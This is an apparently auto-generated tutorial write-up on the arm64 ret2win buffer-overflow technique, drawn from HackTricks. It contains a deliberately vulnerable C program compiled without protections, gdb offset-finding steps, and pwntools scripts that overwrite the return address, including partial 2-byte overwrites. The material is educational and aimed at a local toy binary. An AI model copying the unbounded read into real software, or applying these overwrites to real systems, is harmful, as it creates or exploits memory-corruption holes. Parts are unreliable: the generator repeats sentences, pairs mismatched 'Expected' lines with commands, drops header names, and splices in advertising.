# Ret2win - arm64

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-95D6D0128AF1A5A4`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/stack-overflow/ret2win/ret2win-arm64.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/stack-overflow/ret2win/ret2win-arm64.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Unknown
**Difficulty:** 

## Description

This example was created using GEF: Stat gdb with gef, create pattern and use it: arm64 will try to return to the address in the register x30 (which was compromised), we can use that to find the pattern offset: The offset is 72 (9x48).

## Concept

This example was created using GEF: Stat gdb with gef, create pattern and use it: arm64 will try to return to the address in the register x30 (which was compromised), we can use that to find the pattern offset: The offset is 72 (9x48).

## Objective

Reproduce the documented solution for Ret2win - arm64 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Code&#x20;
- Code&#x20; (command 2)
- Pattern option
- Pattern option (command 2)

## Tools

python, pwntools, gdb, objdump, file

## Phases

### analysis: Code&#x20;

Compile without pie and canary:

```c
#include 
#include 

void win() {
    printf("Congratulations!\n");
}

void vulnerable_function() {
    char buffer[64];
    read(STDIN_FILENO, buffer, 256); // <-- bof vulnerability
}

int main() {
    vulnerable_function();
    return 0;
}
```

### analysis: Code&#x20; (command 2)

Compile without pie and canary:

```bash
clang -o ret2win ret2win.c -fno-stack-protector -Wno-format-security -no-pie
```

### analysis: Pattern option

This example was created using GEF: Stat gdb with gef, create pattern and use it: arm64 will try to return to the address in the register x30 (which was compromised), we can use that to find the pattern offset: The offset is 72 (9x48).

```bash
gdb -q ./ret2win
pattern create 200
run
```

**Expected:** return to the address in the register x30 (which was compromised), we can use that to find the pattern offset: The offset is 72 (9x48).

### analysis: Pattern option (command 2)

This example was created using GEF: Stat gdb with gef, create pattern and use it: arm64 will try to return to the address in the register x30 (which was compromised), we can use that to find the pattern offset: The offset is 72 (9x48).

```bash
pattern search $x30
```

**Expected:** return to the address in the register x30 (which was compromised), we can use that to find the pattern offset: The offset is 72 (9x48).

### analysis: Stack offset option

Start by getting the stack address where the pc register is stored: Now set a breakpoint after the read() and continue until the read() is executed and set a pattern such as 13371337: Find where this pattern is stored in memory: Then: 0xfffffffff148 - 0xfffffffff100 = 0x48 = 72

```bash
gdb -q ./ret2win
b *vulnerable_function + 0xc
run
info frame
```

**Expected:** b *vulnerable_function+28
c

### analysis: Regular

Get the address of the win function: Exploit:

```bash
objdump -d ret2win | grep win
ret2win:     file format elf64-littleaarch64
00000000004006c4 :
```

### analysis: Regular (command 2)

Get the address of the win function: Exploit:

```python
from pwn import *

# Configuration
binary_name = './ret2win'
p = process(binary_name)

# Prepare the payload
offset = 72
ret2win_addr = p64(0x00000000004006c4)
payload = b'A' * offset + ret2win_addr

# Send the payload
p.send(payload)

# Check response
print(p.recvline())
p.close()
```

### analysis: Off-by-1

Actually this is going to by more like a off-by-2 in the stored PC in the stack. Instead of overwriting all the return address we are going to overwrite only the last 2 bytes with 0x06c4. You can find another off-by-one example in ARM64 in https://8ksec.io/arm64-reversing-and-exploitation-part-9-exploiting-an-off-by-one-overflow-vulnerability/, which is a real off-by-one in a fictitious vulnerability.

```python
from pwn import *

# Configuration
binary_name = './ret2win'
p = process(binary_name)

# Prepare the payload
offset = 72
ret2win_addr = p16(0x06c4)
payload = b'A' * offset + ret2win_addr

# Send the payload
p.send(payload)

# Check response
print(p.recvline())
p.close()
```

**Expected:** return address we are going to overwrite only the last 2 bytes with 0x06c4.

### analysis: Off-by-2

Without a leak we don't know the exact address of the winning function but we can know the offset of the function from the binary and knowing that the return address we are overwriting is already pointing to a close address, it's possible to leak the offset to the win function (0x7d4) in this case and just use that offset: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or

```python
from pwn import *

# Configuration
binary_name = './ret2win'
p = process(binary_name)

# Prepare the payload
offset = 72
ret2win_addr = p16(0x07d4)
payload = b'A' * offset + ret2win_addr

# Send the payload
p.send(payload)

# Check response
print(p.recvline())
p.close()
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/stack-overflow/ret2win/ret2win-arm64.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/stack-overflow/ret2win/ret2win-arm64.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
